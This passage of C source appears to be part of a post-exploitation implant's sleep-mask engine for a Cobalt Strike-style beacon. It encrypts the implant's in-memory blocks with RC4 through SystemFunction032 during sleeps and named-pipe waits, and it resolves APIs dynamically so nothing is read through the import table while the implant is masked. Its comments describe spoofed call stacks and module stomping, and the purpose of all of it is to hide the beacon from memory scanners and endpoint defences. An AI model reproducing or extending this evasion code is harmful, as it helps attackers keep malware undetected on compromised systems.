	 * per-block 'u'/'U' lines make the round trip auditable: u == m,
	 * U == C for every block. */
	for (i = 0; i < nblocks; i++) {
		g3_log_n(&mctx.io, 'u', (unsigned int)i, g3_chk(blocks[i].ptr, blocks[i].len), 0);
		g3_rc4(mctx.fn, blocks[i].ptr, blocks[i].len, key, (unsigned int)i);
		g3_log_n(&mctx.io, 'U', (unsigned int)i, g3_chk(blocks[i].ptr, blocks[i].len), 0);
	}
	g3_log_n(&mctx.io, 'D', 0, 0, 0);

	/* post-unmask: everything is plaintext again, plain loops still */
	for (i = 0; i < 16; i++)
		key[i] = 0;
	for (i = 0; i < (int)sizeof(mctx); i++)
		((unsigned char *)&mctx)[i] = 0;
	return TRUE;
}

#else /* x86's engine needs one thing, and the pipe wait below asks for it here */

static BOOL g3x_inited;

static BOOL g3x_init(void)
{
	g_sf032 = (G3_SF032)GetProcAddress(GetModuleHandleA("advapi32.dll"), "SystemFunction032");
	return g_sf032 != NULL;
}

static BOOL g3_engine_ready(void)
{
	if (!g3x_inited)
		g3x_inited = g3x_init();
	return g3x_inited;
}

#endif /* _M_X64 */

/* ================= the pipe wait (both arches) =================
 *
 * The 4.5 wait-mask trampoline was never implemented here (INT3
 * placeholders, defused in round 16): the pipe/TCP channel waits ran
 * unmasked as a result. This restores masking with the gen3 machinery:
 * the blocking wait runs between mask and unmask through pre-resolved
 * pointers only - the same window contract as the sleep path, minus the
 * timers (an indefinite wait has no wake time to schedule beats around,
 * and skipping them makes the wait CFG-immune for free). */

typedef struct {
	BOOL (WINAPI *pConnectNamedPipe)(HANDLE, LPOVERLAPPED);
	DWORD (WINAPI *pGetLastError)(void);
	HANDLE pipe;
	BOOL   r;
	DWORD  err;
} G3_PIPEWAIT;

static void g3_wait_cnp(void * v)
{
	G3_PIPEWAIT * w = (G3_PIPEWAIT *)v;

	w->r = w->pConnectNamedPipe(w->pipe, NULL);
	w->err = w->pGetLastError();
}

BOOL gen3_wait_pipe(HANDLE pipe)
{
	unsigned char key[16];
	G3_BLOCK blocks[G3_MAX_BLOCKS];
	G3_MASKCTX mctx;
	G3_PIPEWAIT w;
	int nblocks;
	int i;

	if (gparms == NULL)
		gargle_setup_parms(NULL, NULL, 0);
	if (!g3_engine_ready())
		return FALSE;

	w.pConnectNamedPipe = (BOOL (WINAPI *)(HANDLE, LPOVERLAPPED))
		GetProcAddress(GetModuleHandleA("kernel32.dll"), "ConnectNamedPipe");
	w.pGetLastError = (DWORD (WINAPI *)(void))
		GetProcAddress(GetModuleHandleA("kernel32.dll"), "GetLastError");
	if (w.pConnectNamedPipe == NULL || w.pGetLastError == NULL)
		return FALSE;
	w.pipe = pipe;
	w.r = FALSE;
	w.err = 0;

	{
		unsigned int * k = (unsigned int *)key;
		for (i = 0; i < 4; i++)
			k[i] = bigger_rand();
	}

	nblocks = g3_snapshot_blocks(blocks, G3_MAX_BLOCKS, NULL);
	if (nblocks == 0)
		return FALSE;

	mctx.blocks = blocks;
	mctx.nblocks = nblocks;
	for (i = 0; i < 16; i++)
		mctx.key[i] = key[i];
	mctx.fn = g_sf032;
#if defined(G3_TRACE) && defined(_M_X64)
	mctx.io = g_io;
#endif

	/* the window: mask everything, block on the caller's primitive,
	 * unmask. The callback contract (frame-locals only) is the same one
	 * the sleep path proved across 2000+ audited windows. */
	g3_mask_all_cb(&mctx);
	g3_wait_cnp(&w);
	for (i = 0; i < nblocks; i++)
		g3_rc4(mctx.fn, blocks[i].ptr, blocks[i].len, key, (unsigned int)i);

	for (i = 0; i < 16; i++)
		key[i] = 0;
	for (i = 0; i < (int)sizeof(mctx); i++)
		((unsigned char *)&mctx)[i] = 0;

	if (w.r || w.err == ERROR_PIPE_CONNECTED)
		return TRUE; /* connected (or a client had connected before us) */
	return FALSE;   /* caller takes the plan-B loop for error handling */
}

#if defined(_M_X64)
/* snapshot accessor for the BOF-window engine (see sleepmask_bofwin.cpp):
 * the same block list gen3_sleep masks, plus the first .text section span
 * so the window can mask it separately. Runs before any region is touched. */
int g3_snapshot_for_bofwin(G3_HEADER_BLOCK * out, int max, DWORD * text_span)
{
	/* same layout as G3_BLOCK - the accessor exists so callers outside the
	 * gen3 translation unit can reuse the snapshot without the private type */
	return g3_snapshot_blocks((G3_BLOCK *)out, max, text_span);
}

#else /* !_M_X64: x86 - the mask without the spoofed call stack.
       *
       * The x64 entry has two halves: the RC4 mask over the block list (both
       * arches now) and the window the main thread waits in - timers driving
       * NtContinue with forged CONTEXTs, which keeps the sleeping thread's
       * stack showing a system call chain. The second half is x64 machinery
       * (unwind-info frame sizes, register ROP); it was not ported. The
       * window here is the one the x64 entry uses for short sleeps: the mask,
       * a plain Sleep on this thread, the unmask. The stack while it waits is
       * the beacon's own - in a module-stomped image its return addresses are
       * inside a signed system DLL's mapping.
       *
       * Size: the first cut of this was taken out of x86 in round 23 for
       * ~2.5 KB against a ~2 KB margin (the official x86 stager's stage
       * buffer, 247840 bytes). That cap is gone - x86 stageless is delivered
       * raw - and the official sleepmask BOF crashes in WOW64 (blob+0x3b), so
       * this engine is the only mask x86 has. The engine's init (g3x_init,
       * g3_engine_ready) stands above the pipe wait, which uses it. */

typedef void (WINAPI *G3X_SLEEP)(DWORD);

/* the window, in one frame: between the mask and the return nothing is read
 * from the image but this code - no static data, no import through the IAT
 * (Sleep's address was resolved before the mask). */
__declspec(noinline) static void g3x_window(DWORD time, G3X_SLEEP psleep, G3_MASKFN maskfn, void * ctx)
{
	maskfn(ctx);
	psleep(time);
}

BOOL gen3_sleep(DWORD time)
{
	unsigned char key[16];
	G3_BLOCK blocks[G3_MAX_BLOCKS];
	G3_MASKCTX mctx;
	G3X_SLEEP psleep;
	int nblocks;
	int i;

	/* gparms is set up lazily (the x64 entry says how) */
	if (gparms == NULL)
		gargle_setup_parms(NULL, NULL, 0);
	if (!g3_engine_ready())
		return FALSE;
	psleep = (G3X_SLEEP)GetProcAddress(GetModuleHandleA("kernel32.dll"), "Sleep");
	if (psleep == NULL)
		return FALSE;

	{
		unsigned int * k = (unsigned int *)key;
		for (i = 0; i < 4; i++)
			k[i] = bigger_rand();
	}

	nblocks = g3_snapshot_blocks(blocks, G3_MAX_BLOCKS, NULL);
	if (nblocks == 0)
		return FALSE; /* nothing to mask: the caller's plain sleep is the same sleep */

	mctx.blocks = blocks;
	mctx.nblocks = nblocks;
	for (i = 0; i < 16; i++)
		mctx.key[i] = key[i];
	mctx.fn = g_sf032;

	g3x_window(time, psleep, g3_mask_all_cb, &mctx);

	/* still masked here, as after the x64 window: fn from the pre-mask copy,
	 * the block list and the key from this frame, no static data */
	for (i = 0; i < nblocks; i++)
		g3_rc4(mctx.fn, blocks[i].ptr, blocks[i].len, key, (unsigned int)i);

	/* plaintext again */
	for (i = 0; i < 16; i++)
		key[i] = 0;
	for (i = 0; i < (int)sizeof(mctx); i++)
		((unsigned char *)&mctx)[i] = 0;
	return TRUE;
}

BOOL g3_gate_frames(unsigned long long retaddr_out[4], unsigned long sizes_out[4])
{
	(void)retaddr_out; (void)sizes_out;
	return FALSE;
}

BOOL g3_gate_frame_size_at(unsigned long long addr, DWORD * out)
{
	(void)addr; (void)out;
	return FALSE;
}

#endif /* _M_X64 */
